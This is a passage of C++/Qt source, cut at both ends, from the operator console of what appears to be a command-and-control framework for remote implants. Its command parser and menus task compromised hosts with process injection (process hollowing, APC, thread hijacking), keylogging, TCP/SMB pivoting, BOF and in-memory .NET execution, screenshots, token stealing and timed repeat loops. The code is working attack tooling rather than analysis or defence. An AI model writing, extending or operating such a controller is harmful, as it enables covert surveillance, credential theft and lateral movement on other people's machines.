            QStringLiteral("createremotethread"),
            QStringLiteral("apc"),
            QStringLiteral("processhollowing"),
            QStringLiteral("threadhijack"),
        };
        const QString method = tokens.at(0).toLower();
        if (!kInjectMethods.contains(method)) {
            say(QStringLiteral("unknown inject method '%1' (available: %2)")
                    .arg(method, kInjectMethods.join(QStringLiteral(", "))));
            return;
        }
        qint64 pid = 0;
        if (!parseU32(tokens.at(1), &pid)) {
            say(QStringLiteral("pid must be an integer 1-%1")
                    .arg(4294967295LL));
            return;
        }
        const QString source = tokens.at(2);
        QString injectType = QStringLiteral("inject");
        QJsonObject injectArgs;
        injectArgs.insert(QStringLiteral("method"), method);
        injectArgs.insert(QStringLiteral("pid"), pid);
        bool numeric = !source.isEmpty();
        for (const QChar ch : source) {
            numeric = numeric && ch.isDigit();
        }
        QString sourceDesc;
        if (numeric) {
            // Numeric token: a payload id (the server reads that
            // payload's built 'bin' artifact at dispatch time).
            const qint64 payloadId = source.toLongLong();
            injectArgs.insert(QStringLiteral("payload_id"), payloadId);
            sourceDesc = QStringLiteral("payload %1").arg(payloadId);
        } else {
            // Otherwise a local blob file, shipped like `upload`. The
            // read is checked BEFORE the task is built (audit §2.1: the
            // old code set the type first, so an unreadable blob left a
            // half-task that the server rejected for a missing source).
            QByteArray raw;
            QString readError;
            if (!readFileChecked(source, &raw, &readError)) {
                say(readError);
                return;
            }
            injectArgs.insert(QStringLiteral("data_b64"),
                              QString::fromLatin1(raw.toBase64()));
            sourceDesc = QStringLiteral("file %1").arg(source);
        }
        outType = injectType;
        outArgs = injectArgs;
        // Explicit dispatch confirmation so the method, the target and
        // the blob's origin are visible before the result lands (the
        // task's own output arrives in this same log later).
        say(QStringLiteral("inject: %1 -> PID %2 (%3)")
                .arg(method, QString::number(pid), sourceDesc));
    } else if (cmd == QLatin1String("keylog")) {
        const QStringList tokens = checkedTokens(rest);
        if (tokens.isEmpty()) {
            say(QStringLiteral("usage: keylog start|stop|flush [interval]"));
            return;
        }
        const QString action = tokens.first().toLower();
        if (action != QLatin1String("start") &&
            action != QLatin1String("stop") &&
            action != QLatin1String("flush")) {
            say(QStringLiteral("usage: keylog start|stop|flush [interval]"));
            return;
        }
        // Dedicated task type (implant/src/keylog.c): start begins
        // capture (optional auto-flush interval in seconds), flush
        // reports the delta since the last report, stop tears the
        // capture down and reports the FULL buffer. Auto-flush deltas
        // keep riding the start task's result stream once it is done.
        QString keylogType = QStringLiteral("keylog");
        QJsonObject keylogArgs;
        keylogArgs.insert(QStringLiteral("action"), action);
        if (action == QLatin1String("start") && tokens.size() > 1) {
            qint64 interval = 0;
            if (tokens.size() > 2 || !parseU32(tokens.at(1), &interval)) {
                say(QStringLiteral("usage: keylog start [interval] — "
                                   "interval: auto-flush seconds, 1-%1 "
                                   "(omit: flush/stop only)")
                        .arg(4294967295LL));
                return;
            }
            keylogArgs.insert(QStringLiteral("interval"), interval);
        } else if (tokens.size() > 1) {
            say(QStringLiteral("usage: keylog start [interval] — the "
                               "interval applies to `start` only"));
            return;
        }
        outType = keylogType;
        outArgs = keylogArgs;
    } else if (cmd == QLatin1String("pivot")) {
        const QStringList tokens = checkedTokens(rest);
        const QString usage = QStringLiteral(
            "usage: pivot tcp <port> [bind] | pivot smb <local-pipe> [--allow-all]");
        if (tokens.size() < 2) {
            say(usage);
            return;
        }
        const QString mode = tokens.first().toLower();
        outType = QStringLiteral("pivot");
        if (mode == QLatin1String("tcp")) {
            if (tokens.size() > 3) {
                say(usage);
                return;
            }
            bool ok = false;
            const qint64 port = tokens.at(1).toLongLong(&ok);
            if (!ok || port < 1 || port > 65535) {
                say(QStringLiteral("usage: pivot tcp <port> [bind] — port: 1-65535"));
                return;
            }
            outArgs.insert(QStringLiteral("type"), QStringLiteral("tcp"));
            outArgs.insert(QStringLiteral("port"), port);
            if (tokens.size() > 2) {
                outArgs.insert(QStringLiteral("bind"), tokens.at(2));
            }
        } else if (mode == QLatin1String("smb")) {
            if (tokens.size() > 3 ||
                (tokens.size() == 3 && tokens.at(2) != QLatin1String("--allow-all"))) {
                say(usage);
                return;
            }
            const QString pipe = tokens.at(1).trimmed();
            if (pipe.isEmpty() || pipe.size() > 256 ||
                pipe.contains(QChar('\n')) || pipe.contains(QChar('\r'))) {
                say(QStringLiteral("pivot smb requires a local pipe path of at "
                                   "most 256 characters"));
                return;
            }
            outArgs.insert(QStringLiteral("type"), QStringLiteral("smb"));
            outArgs.insert(QStringLiteral("pipe"), pipe);
            if (tokens.size() == 3) {
                outArgs.insert(QStringLiteral("allow_all"), true);
            }
        } else {
            say(usage);
            return;
        }
        // The server validates and serializes the typed pivot args. SMB is
        // deliberately a pivot-only child transport, never an HTTP fallback.
    } else if (cmd == QLatin1String("bof")) {
        const QStringList tokens = checkedTokens(rest);
        if (tokens.isEmpty()) {
            // Bare "bof": fall back to the BOFs tab's selected row, so the
            // operator can run what they are looking at without retyping.
            const QJsonObject selected = selectedArtifactRecord(m_bofsTable);
            if (selected.isEmpty()) {
                say(QStringLiteral("usage: bof <name-or-id> [args...] — args may "
                                   "carry i:/s:/Z:/b:/z: type prefixes; or select "
                                   "an object in the BOFs tab"));
                return;
            }
            // Recursive parse of the explicit numeric form (the caller
            // echoes the typed line; no second echo here — and a
            // timeloop inner command resolves the same way).
            parseCommand(QStringLiteral("bof %1")
                             .arg(QString::number(jsonId(selected.value(
                                 QStringLiteral("id"))))),
                         agentId, type, args);
            return;
        }
        // Resolve <name-or-id> to a stored bof id. NAME FIRST (audit
        // §6.4): a stored object named "123" used to be addressed as id
        // 123 — a different record — whenever such an id existed; the
        // cached name list wins, and only a miss falls through to the
        // numeric-id reading (the server re-checks the row at creation).
        const QString source = tokens.first();
        qint64 resolvedId = 0;
        QString resolvedName;
        for (const QJsonValue &value : m_bofs) {
            const QJsonObject bof = value.toObject();
            if (bof.value(QStringLiteral("name")).toString() != source) {
                continue;
            }
            resolvedId = jsonId(bof.value(QStringLiteral("id")));
            resolvedName = source;
            break;
        }
        if (resolvedId == 0) {
            bool ok = false;
            const qint64 bofId = source.toLongLong(&ok);
            if (ok && bofId > 0) {
                resolvedId = bofId;
            }
        }
        if (resolvedId == 0) {
            refreshBofs();
            say(QStringLiteral("unknown bof '%1' — upload it in the BOFs tab "
                               "(the list refreshed; try again)")
                    .arg(source));
            return;
        }
        // The object itself is resolved server-side at dispatch (the bofs
        // table's bytes ride TK_DATA, the inject precedent); argv rides
        // the args list. A token may carry a bof_pack type prefix -
        // i:/s:/Z:/b:/z: - selecting the datap-blob field layout the
        // implant packs for that argument (bare tokens are string
        // fields; "--" escapes a value that itself starts with a
        // prefix). The collected schema rides the task's "format" arg
        // (TK_PATH at dispatch, the dotnet-mode precedent); it is
        // omitted entirely when every token was bare, so the string-only
        // wire shape is unchanged.
        outType = QStringLiteral("bof");
        outArgs.insert(QStringLiteral("bof_id"), resolvedId);
        if (tokens.size() > 1) {
            QJsonArray argList;
            QString format;
            bool typed = false;
            for (int i = 1; i < tokens.size(); ++i) {
                QString token = tokens.at(i);
                QChar field; // null = bare (string field)
                if (token.startsWith(QLatin1String("--"))) {
                    token = token.mid(2); // escape: force a string field
                } else if (token.size() >= 2 &&
                           token.at(1) == QLatin1Char(':')) {
                    const QChar c = token.at(0);
                    if (c == QLatin1Char('z') || c == QLatin1Char('Z') ||
                        c == QLatin1Char('i') || c == QLatin1Char('s') ||
                        c == QLatin1Char('b')) {
                        field = c;
                        token = token.mid(2);
                        typed = true;
                    }
                }
                argList.append(token);
                format.append(field.isNull() ? QLatin1Char('z') : field);
            }
            outArgs.insert(QStringLiteral("args"), argList);
            if (typed) {
                outArgs.insert(QStringLiteral("format"), format);
            }
        }
        say(QStringLiteral("bof: %1 (%2)")
                .arg(resolvedName.isEmpty() ? QString::number(resolvedId)
                                            : resolvedName,
                     QString::number(resolvedId)));
    } else if (cmd == QLatin1String("dotnet")) {
        const QStringList tokens = checkedTokens(rest);
        // The mode is ALWAYS explicit (no silent fallback - the executors
        // are completely different: in-process CLR hosting vs a spawned
        // process), so a bare `dotnet <name>` or a missing/bad mode shows
        // the usage instead of guessing.
        if (tokens.isEmpty() ||
            (tokens.first() != QLatin1String("inline") &&
             tokens.first() != QLatin1String("subproc"))) {
            say(QStringLiteral("usage: dotnet inline|subproc <name[@version]-or-id> [args...]"));
            return;
        }
        const QString mode = tokens.first();
        QString source;
        if (tokens.size() >= 2) {
            source = tokens.at(1);
        } else {
            // No name token: fall back to the Dotnet tab's selected row —
            // the bof parser has had this since forever and the usage
            // text promised it (audit §6.4).
            const QJsonObject selected = selectedArtifactRecord(m_dotnetsTable);
            if (selected.isEmpty()) {
                say(QStringLiteral("usage: dotnet inline|subproc "
                                   "<name[@version]-or-id> [args...] — or "
                                   "select a file in the Dotnet tab"));
                return;
            }
            parseCommand(QStringLiteral("dotnet %1 %2")
                             .arg(mode,
                                  QString::number(jsonId(selected.value(
                                      QStringLiteral("id"))))),
                         agentId, type, args);
            return;
        }
        // Resolve <name[@version]-or-id> to a stored dotnet id. NAME
        // FIRST (audit §6.4): the full source is matched against cached
        // names before any @-splitting (a legal name CONTAINING "@" was
        // otherwise unaddressable except by numeric id), then the
        // name@version split, then the numeric-id reading.
        qint64 resolvedId = 0;
        QString resolvedName;
        for (const QJsonValue &value : m_dotnets) {
            const QJsonObject dotnet = value.toObject();
            if (dotnet.value(QStringLiteral("name")).toString() != source) {
                continue;
            }
            resolvedId = jsonId(dotnet.value(QStringLiteral("id")));
            resolvedName = source;
            break;
        }
        if (resolvedId == 0) {
            const int separator = source.indexOf(QLatin1Char('@'));
            const QString sourceName =
                separator < 0 ? source : source.left(separator);
            const QString sourceVersion =
                separator < 0 ? QString() : source.mid(separator + 1);
            for (const QJsonValue &value : m_dotnets) {
                const QJsonObject dotnet = value.toObject();
                if (dotnet.value(QStringLiteral("name")).toString() != sourceName) {
                    continue;
                }
                const QString version =
                    dotnet.value(QStringLiteral("dotnet_version")).toString();
                if (!sourceVersion.isEmpty() && version != sourceVersion) {
                    continue;
                }
                resolvedId = jsonId(dotnet.value(QStringLiteral("id")));
                resolvedName =
                    separator < 0 ? source
                                   : sourceName + QLatin1Char('@') + sourceVersion;
                break;
            }
        }
        if (resolvedId == 0) {
            bool ok = false;
            const qint64 dotnetId = source.toLongLong(&ok);
            if (ok && dotnetId > 0) {
                resolvedId = dotnetId;
            }
        }
        if (resolvedId == 0) {
            refreshDotnets();
            say(QStringLiteral("unknown dotnet '%1' — upload it in the Dotnet "
                               "tab (the list refreshed; try again)")
                    .arg(source));
            return;
        }
        // The file itself is resolved server-side at dispatch (the
        // dotnets table's bytes ride TK_DATA, the bof precedent); the
        // mode rides TK_PATH and argv the args list.
        outType = QStringLiteral("dotnet");
        outArgs.insert(QStringLiteral("mode"), mode);
        outArgs.insert(QStringLiteral("dotnet_id"), resolvedId);
        if (tokens.size() > 2) {
            QJsonArray argList;
            for (int i = 2; i < tokens.size(); ++i) {
                argList.append(tokens.at(i));
            }
            outArgs.insert(QStringLiteral("args"), argList);
        }
        say(QStringLiteral("dotnet %1: %2 (%3)")
                .arg(mode,
                     resolvedName.isEmpty() ? QString::number(resolvedId)
                                            : resolvedName,
                     QString::number(resolvedId)));
    } else {
        say(
            QStringLiteral("unknown command: %1 — type 'help' for the list").arg(cmd));
        return;
    }

    // The whole command validated: hand the task to the caller. Every
    // error path above returned BEFORE this point, so a usage error can
    // never leave a partial task behind (audit §2.1).
    type = outType;
    args = outArgs;
}

// The `timeloop` wrapper (docs/protocol.md "TimeLoop"): subcommands plus
// the "<count> <interval_sec> <command...>" form. The loop itself is
// server-side (the loops table + the scheduler fiber); the client only
// creates, lists and stops. The inner command rides the shared parser, so
// every task type works as a loop body.
void MainWindow::runTimeloop(const QString &rest, const QString &agentId)
{
    auto say = [this, agentId](const QString &text) {
        if (agentId.isEmpty()) {
            appendConsole(text);
        } else {
            appendAgentLog(agentId, text);
        }
    };
    // Unterminated-quote detection (audit §6.4 — see parseCommand).
    auto checkedTokens = [&say](const QString &rest) -> QStringList {
        bool ok = true;
        const QStringList tokens = tokenizeArgs(rest, &ok);
        if (!ok) {
            say(QStringLiteral("unterminated quote in command line"));
        }
        return tokens;
    };

    const QStringList tokens = checkedTokens(rest);
    if (tokens.isEmpty()) {
        say(QStringLiteral("usage: timeloop <count> <interval_sec> <command...> "
                          "| timeloop list | timeloop stop <id>"));
        return;
    }

    const QString sub = tokens.first().toLower();
    if (sub == QLatin1String("list")) {
        m_api.listLoops(agentId);
        return;
    }
    if (sub == QLatin1String("stop")) {
        bool ok = false;
        const qint64 id = tokens.value(1).toLongLong(&ok);
        if (tokens.size() != 2 || !ok || id <= 0) {
            say(QStringLiteral("usage: timeloop stop <id>"));
            return;
        }
        // The originating agent rides the confirmation (audit §7.4):
        // "stopped" lands in THIS implant's console even if the
        // selection moved while the request was in flight.
        m_api.deleteLoop(id, agentId);
        return;
    }

    // "<count> <interval_sec> <command...>". The server enforces the
    // bounds (count 1..10000, interval 0..604800); reject parse failures
    // and negatives here for a fast, local message.
    if (tokens.size() < 3) {
        say(QStringLiteral("usage: timeloop <count> <interval_sec> <command...>"));
        return;
    }
    bool countOk = false;
    bool intervalOk = false;
    const int count = tokens.at(0).toInt(&countOk);
    const int intervalSec = tokens.at(1).toInt(&intervalOk);
    if (!countOk || !intervalOk || count < 1 || intervalSec < 0) {
        say(QStringLiteral("timeloop: count and interval_sec must be integers, "
                          "count >= 1, interval_sec >= 0"));
        return;
    }

    // Rebuild the inner command from the RAW text: tokenizeArgs strips
    // quotes, and the inner command must keep them ('exec "C:\Program
    // Files\app.exe"'). The first two tokens are plain numbers, so a
    // whitespace scan skips them safely.
    int pos = 0;
    for (int token = 0; token < 2; ++token) {
        while (pos < rest.size() &&
               (rest.at(pos) == QLatin1Char(' ') ||
                rest.at(pos) == QLatin1Char('\t'))) {
            ++pos;
        }
        while (pos < rest.size() && rest.at(pos) != QLatin1Char(' ') &&
               rest.at(pos) != QLatin1Char('\t')) {
            ++pos;
        }
    }
    const QString inner = rest.mid(pos).trimmed();
    if (inner.isEmpty()) {
        say(QStringLiteral("timeloop: missing inner command"));
        return;
    }

    QString type;
    QJsonObject args;
    parseCommand(inner, agentId, type, args);
    if (type.isEmpty()) {
        return; // usage error already said into the log
    }

    // Register the dispatch like a direct command: the FIRST iteration's
    // task events match it and render beacon-style. Later iterations
    // carry the server's args.loop tag instead (matched by
    // loopIterationOf in the task_complete handler). Like direct
    // commands, the entry is stamped with the created task's id by the
    // creation announcement and rolled back on a failed creation
    // (audit §2.2).
    ConsoleDispatch dispatch;
    dispatch.agentId = agentId;
    dispatch.type = type;
    dispatch.args = args;
    m_consoleDispatches.append(dispatch);
    while (m_consoleDispatches.size() > 256) {
        m_consoleDispatches.removeFirst();
    }
    m_api.createLoop(agentId, type, args, count, intervalSec);
}

// TimeLoop iteration tag (docs/protocol.md "TimeLoop"): server-created
// iteration tasks carry args.loop = {id, iteration, total}. *header* gets
// the "[loop 3/12] <type> <args>" console prefix; it may be null (a
// tag-presence check only). False for tasks without a usable tag.
bool MainWindow::loopIterationOf(const QJsonObject &task, QString *header)
{
    const QJsonObject args = task.value(QStringLiteral("args")).toObject();
    const QJsonValue tag = args.value(QStringLiteral("loop"));
    if (!tag.isObject()) {
        return false;
    }
    const QJsonObject tagObj = tag.toObject();
    const int total = tagObj.value(QStringLiteral("total")).toInt();
    if (total <= 0) {
        return false;
    }
    if (header) {
        const QString summary = taskArgsSummary(args);
        *header = QStringLiteral("[loop %1/%2] %3%4")
                      .arg(tagObj.value(QStringLiteral("iteration")).toInt())
                      .arg(total)
                      .arg(task.value(QStringLiteral("type")).toString())
                      .arg(summary.isEmpty() ? QString()
                                             : QLatin1Char(' ') + summary);
    }
    return true;
}

// One-line summary of a task's args for the [loop i/N] console header:
// the command/path/argv keys in command order first, then any other
// scalar arg. Bulky blobs (data_b64), boolean flags and the loop tag
// itself never ride.
QString MainWindow::taskArgsSummary(const QJsonObject &args)
{
    static const char *const kPrimary[] = {"command", "path", "args"};
    static const char *const kSkip[] = {"loop", "data_b64", "overwrite", "hidden"};

    QStringList parts;
    for (const char *key : kPrimary) {
        const QJsonValue value = args.value(QLatin1String(key));
        if (value.isString()) {
            const QString text = value.toString();
            if (!text.isEmpty()) {
                parts << text;
            }
        } else if (value.isArray()) {
            QStringList elements;
            for (const QJsonValue &element : value.toArray()) {
                elements << element.toString();
            }
            if (!elements.isEmpty()) {
                parts << elements.join(QLatin1Char(' '));
            }
        }
    }
    for (auto it = args.constBegin(); it != args.constEnd(); ++it) {
        const QString key = it.key();
        bool handled = false;
        for (const char *entry : kPrimary) {
            if (key == QLatin1String(entry)) {
                handled = true;
                break;
            }
        }
        for (const char *entry : kSkip) {
            if (key == QLatin1String(entry)) {
                handled = true;
                break;
            }
        }
        if (handled) {
            continue;
        }
        const QJsonValue &value = it.value();
        if (value.isString()) {
            parts << value.toString();
        } else if (value.isBool()) {
            if (value.toBool()) {
                parts << key; // flag-style arg (e.g. the upload --hidden)
            }
        } else if (value.isDouble()) {
            // Numeric args (pid, seconds, ids) ride as plain numbers.
            parts << QString::number(value.toDouble(), 'g', 12);
        }
    }
    return parts.join(QLatin1Char(' '));
}

// ------------------------------------------------- agents-table quick actions

namespace {

struct AgentQuickAction {
    const char *label;
    const char *tooltip;
    void (MainWindow::*fn)();
};

// Adding a quick action = adding a row here (plus the implementation).
const AgentQuickAction kAgentQuickActions[] = {
    {"View process tree",
     "Run `ps` on this implant and show the hierarchy in the "
     "Processes tab",
     &MainWindow::quickActionProcesses},
    {"Browse files",
     "Open the implant's filesystem in the Files tab: folder tree "
     "on the left, file list on the right (one folder per request, "
     "on demand)",
     &MainWindow::quickActionFiles},
    {"Capture screenshot",
     "Take a virtual-desktop screenshot; the capture lands in the "
     "Screenshots tab when it completes",
     &MainWindow::quickActionScreenshot},
    {"Adjust sleep...",
     "Change this implant's check-in interval and jitter",
     &MainWindow::quickActionSleep},
    {"Kill implant",
     "Send the kill task: the implant reports once more, then exits "
     "(the row stays until deleted)",
     &MainWindow::quickActionKill},
};

// Appends the shared per-agent quick actions to a menu. The agents-table
// right-click and the graph's node context menu offer the same set.
void appendAgentQuickActions(QMenu *menu, MainWindow *window)
{
    for (const AgentQuickAction &entry : kAgentQuickActions) {
        auto *action = menu->addAction(QString::fromUtf8(entry.label));
        action->setToolTip(QString::fromUtf8(entry.tooltip));
        QObject::connect(action, &QAction::triggered, window, entry.fn);
    }
}

} // namespace

void MainWindow::showAgentsMenu(const QPoint &pos)
{
    QTableWidgetItem *item = m_agentsTable->itemAt(pos);
    if (!item) {
        return;
    }
    // Cobalt Strike style: the menu always applies to the implant under
    // the cursor — select it first so every action targets the right row.
    m_agentsTable->setCurrentCell(item->row(), 0);

    QMenu menu(this);
    appendAgentQuickActions(&menu, this);
    menu.exec(m_agentsTable->viewport()->mapToGlobal(pos));
}

// Picks an agent's row in the agents table by id. The table's current row
// IS the app's selection: the command bar, console, bottom panels and the
// graph highlight all hang off it (onAgentRowChanged), so every surface
// that wants to select an implant funnels through here. Returns false
// when no row carries the id — the graph's node handlers abort their
// quick actions then, instead of acting on the PREVIOUS selection (audit
// §3.3: a node created from a hub event can be clicked before the REST
// refresh has added its row).
bool MainWindow::selectAgentRow(const QString &agentId)
{
    if (agentId.isEmpty()) {
        return false;
    }
    for (int r = 0; r < m_agentsTable->rowCount(); ++r) {
        QTableWidgetItem *item = m_agentsTable->item(r, 0);
        if (item && item->data(Qt::UserRole).toString() == agentId) {
            m_agentsTable->setCurrentCell(r, 0);
            return true;
        }
    }
    return false;
}

// A graph node click is a table selection — the command bar, console and
// bottom panels follow through the one selection path. When the row is
// not there yet (the node arrived from a hub event before the agents
// refresh landed), the click asks for a refresh instead of silently
// keeping the previous selection (audit §3.3).
void MainWindow::onGraphAgentSelected(const QString &agentId)
{
    if (!selectAgentRow(agentId)) {
        scheduleAgentRefresh();
        showStatusMessage(QStringLiteral("agent %1 not in the table yet — "
                                         "refreshing")
                              .arg(agentId),
                          kStatusNoticeMs);
    }
}

// Double-click: select + put that implant's console on screen (the Console
// tab shows the SELECTED implant's log; re-dock it if it was closed).
void MainWindow::onGraphAgentOpen(const QString &agentId)
{
    if (!selectAgentRow(agentId)) {
        scheduleAgentRefresh();
        showStatusMessage(QStringLiteral("agent %1 not in the table yet — "
                                         "refreshing")
                              .arg(agentId),
                          kStatusNoticeMs);
        return;
    }
    if (m_consolePage) {
        showTab(m_consolePage);
    }
    m_commandEdit->setFocus();
}

// Right-click on a graph node: select it, then the shared quick actions
// plus the graph-only ones (open console, copy id). The quick actions
// read the SELECTION when they fire, so a failed selection would point
// them at the previous implant: abort the menu instead (audit §3.3).
void MainWindow::onGraphAgentMenu(const QString &agentId, const QPoint &globalPos)
{
    if (!selectAgentRow(agentId)) {
        scheduleAgentRefresh();
        showStatusMessage(QStringLiteral("agent %1 not in the table yet — "
                                         "refreshing")
                              .arg(agentId),
                          kStatusNoticeMs);
        return;
    }
    QMenu menu(this);
    auto *consoleAction = menu.addAction(QStringLiteral("Open console"));
    consoleAction->setToolTip(QStringLiteral(
        "Select this implant and show its log in the Console tab"));
    connect(consoleAction, &QAction::triggered, this,
            [this, agentId]() { onGraphAgentOpen(agentId); });
    auto *copyAction = menu.addAction(QStringLiteral("Copy id"));
    copyAction->setToolTip(QStringLiteral("Copy the agent id to the clipboard"));
    connect(copyAction, &QAction::triggered, this, [agentId]() {
        QApplication::clipboard()->setText(agentId);
    });
    menu.addSeparator();
    appendAgentQuickActions(&menu, this);
    menu.exec(globalPos);
}

void MainWindow::quickActionProcesses()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // showTab re-docks the viewer if its tab was closed, then selects it.
    showTab(m_processTree);
    // The typed-command path: echoes "> ps", registers the dispatch so the
    // raw table renders beacon-style, and onWsEvent feeds the tree.
    runCommandLine(QStringLiteral("ps"));
}

void MainWindow::quickActionFiles()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // showTab re-docks the browser if its tab was closed, then selects it.
    showTab(m_filesBrowser);
    // The cached tree swaps in; autoOpen lists the implant's session cwd
    // (enum_dir with no path) only when it was never listed, so browsing
    // again never wipes what the operator already looked at.
    m_filesBrowser->openAgent(m_selectedAgentId, m_selectedAgentName,
                              /*autoOpen=*/true);
}

void MainWindow::quickActionScreenshot()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // showTab re-docks the gallery if its tab was closed, then selects it.
    showTab(m_screenshotsViewer);
    // The typed-command path: echoes "> screenshot", registers the
    // dispatch, and onWsEvent refetches the gallery when the capture
    // completes — so the new thumbnail appears live in this tab.
    runCommandLine(QStringLiteral("screenshot"));
}

void MainWindow::quickActionSleep()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("sleepDialog"));
    frameDialog(&dialog, QStringLiteral("Adjust sleep"));

    auto *form = new QFormLayout;
    auto *secondsSpin = new QSpinBox;
    secondsSpin->setObjectName(QStringLiteral("sleepSecondsSpin"));
    secondsSpin->setRange(1, 86400);
    secondsSpin->setSuffix(QStringLiteral(" s"));
    auto *jitterSpin = new QSpinBox;
    jitterSpin->setObjectName(QStringLiteral("sleepJitterSpin"));
    jitterSpin->setRange(0, 100);
    jitterSpin->setSuffix(QStringLiteral(" %"));
    // Prefill from the agent row's current values — the server persists
    // them when a sleep task completes.
    secondsSpin->setValue(
        qBound(1, m_selectedAgentJson.value(QStringLiteral("sleep")).toInt(60),
               86400));
    jitterSpin->setValue(
        qBound(0, m_selectedAgentJson.value(QStringLiteral("jitter")).toInt(0),
               100));
    form->addRow(QStringLiteral("Check-in interval"), secondsSpin);
    form->addRow(QStringLiteral("Jitter"), jitterSpin);

    // Standard box: OK is the default action, Cancel rejects. The
    // object names stay put — the demo harness in main.cpp clicks them
    // by name. The factory leaves accepted() wiring to the caller.
    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(
        QStringLiteral("sleepOkButton"));
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(
        QStringLiteral("sleepCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog,
            &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(buttons);

    if (dialog.exec() == QDialog::Accepted) {
        // Back through the typed-command path so the change is echoed and
        // the server's sleep-task persistence updates the agent row.
        runCommandLine(QStringLiteral("sleep %1 %2")
                           .arg(secondsSpin->value())
                           .arg(jitterSpin->value()));
    }
}

void MainWindow::quickActionKill()
{
    if (m_selectedAgentId.isEmpty()) {
        return;
    }
    // Destructive quick action (audit §6.1): the implant exits after its
    // next check-in — confirm with the exact target before dispatching,
    // like every other kill/delete surface.
    if (!confirmDestructive(
            this, QStringLiteral("Kill implant"),
            QStringLiteral("Kill the implant on agent %1? It reports once "
                           "more, then exits (the row stays until deleted).")
                .arg(m_selectedAgentId))) {
        return;
    }
    // The typed-command path: echoes "> kill", registers the dispatch so
    // the implant's final report renders beacon-style.
    runCommandLine(QStringLiteral("kill"));
}

// The "Inject" submenu's dialog: target PID + which server payload to
// ship. The typed command `inject <method> <pid> <payload_id>` covers the
// same ground (including a local blob file instead of a payload id); the
// dialog just makes the common case point-and-click. *agentId* is the
// implant the process tree belongs to: the dispatch targets it even if
// the selection moved while the dialog was open (audit §3.3).
void MainWindow::quickActionInject(const QString &method, qint64 prefillPid,
                                   const QString &agentId)
{
    const QString target =
        agentId.isEmpty() ? m_selectedAgentId : agentId;
    if (target.isEmpty()) {
        return;
    }
    if (target != m_selectedAgentId) {
        // Best effort: follow the action's implant so the console/prompt
        // show it; the dispatch itself uses the explicit id either way.
        selectAgentRow(target);
    }
    QDialog dialog(this);
    dialog.setObjectName(QStringLiteral("injectDialog"));
    const QString targetName =
        m_selectedAgentName.isEmpty() ? target : m_selectedAgentName;
    frameDialog(&dialog, QStringLiteral("Inject into %1").arg(targetName));

    auto *form = new QFormLayout;
    auto *pidSpin = new QSpinBox;
    pidSpin->setObjectName(QStringLiteral("injectPidSpin"));
    // The wire PID space is u32; QSpinBox is int-based, so the range
    // goes as high as it allows (the old 4194303 cap SILENTLY clamped
    // larger, legal PIDs onto a different process — audit §6.5).
    pidSpin->setRange(1, 2147483647);
    // Right-clicking a process row seeds the target; otherwise the
    // operator types it. setValue clamps into the spin's range.
    pidSpin->setValue(prefillPid > 0 ? qMin<qint64>(prefillPid, 2147483647)
                                     : 1000);
    form->addRow(QStringLiteral("Target PID"), pidSpin);

    // Only READY 'bin' payloads are shippable: the server reads the
    // payload's built 'bin' artifact at dispatch time (api.cr), so
    // building/failed rows and non-bin artifacts 400'd every pick
    // (audit §6.4).
    auto *payloadCombo = new QComboBox;
    payloadCombo->setObjectName(QStringLiteral("injectPayloadCombo"));
    int shippable = 0;
    for (const QJsonValue &value : m_payloads) {
        const QJsonObject payload = value.toObject();
        if (payload.value(QStringLiteral("status")).toString() !=
                QLatin1String("ready") ||
            payload.value(QStringLiteral("artifact")).toString() !=
                QLatin1String("bin")) {
            continue;
        }
        const qint64 id = jsonId(payload.value(QStringLiteral("id")));
        payloadCombo->addItem(
            QStringLiteral("#%1  %2 (%3)")
                .arg(QString::number(id))
                .arg(payload.value(QStringLiteral("artifact")).toString())
                .arg(payload.value(QStringLiteral("arch")).toString()),
            id);
        ++shippable;
    }
    if (shippable == 0) {
        // Nothing to ship: an empty list means "build a ready 'bin'
        // payload first" rather than an error.
        payloadCombo->addItem(
            QStringLiteral("(no ready 'bin' payloads — build one in the "
                           "Payloads tab)"));
    } else {
        // Preselect the row highlighted in the Payloads tab, when it is
        // itself shippable.
        const QJsonObject selected = selectedPayload();
        if (!selected.isEmpty()) {
            const qint64 selectedId = jsonId(selected.value(QStringLiteral("id")));
            for (int i = 0; i < payloadCombo->count(); ++i) {
                if (payloadCombo->itemData(i).toLongLong() == selectedId) {
                    payloadCombo->setCurrentIndex(i);
                    break;
                }
            }
        }
    }
    form->addRow(QStringLiteral("Payload"), payloadCombo);

    auto *hint = new QLabel(QStringLiteral(
        "The server ships the payload's built 'bin' blob to the implant "
        "when the task dispatches."));
    hint->setWordWrap(true);
    hint->setStyleSheet(QStringLiteral("color: palette(midtext);"));

    // Standard box: OK is the default action, Cancel rejects. The
    // object names stay put — the demo harness clicks buttons by name.
    auto *buttons = makeOkCancelBox(&dialog);
    buttons->button(QDialogButtonBox::Ok)->setObjectName(
        QStringLiteral("injectOkButton"));
    // The placeholder item carries no payload id: without a real payload
    // there is nothing to dispatch, so OK stays disabled.
    buttons->button(QDialogButtonBox::Ok)->setEnabled(shippable > 0);
    buttons->button(QDialogButtonBox::Cancel)->setObjectName(
        QStringLiteral("injectCancelButton"));
    connect(buttons, &QDialogButtonBox::accepted, &dialog,
            &QDialog::accept);

    auto *root = new QVBoxLayout(&dialog);
    root->addLayout(form);
    root->addWidget(hint);
    root->addWidget(buttons);

    if (dialog.exec() == QDialog::Accepted) {
        const qint64 payloadId = payloadCombo->currentData().toLongLong();
        // Back through the typed-command path so the dispatch is echoed
        // and registered: the result renders beacon-style in this
        // implant's console, exactly like typing it. The explicit agent
        // id keeps the target even if the selection moved.
        runCommandLine(QStringLiteral("inject %1 %2 %3")
                           .arg(method, QString::number(pidSpin->value()),
                                QString::number(payloadId)),
                       target);
    }
}

void MainWindow::quickActionStealToken(qint64 pid, const QString &agentId)
{
    const QString target = agentId.isEmpty() ? m_selectedAgentId : agentId;
    if (target.isEmpty() || pid <= 0) {
        return;
    }
    if (target != m_selectedAgentId) {
        selectAgentRow(target);
    }
    // Back through the typed-command path so the dispatch is echoed and
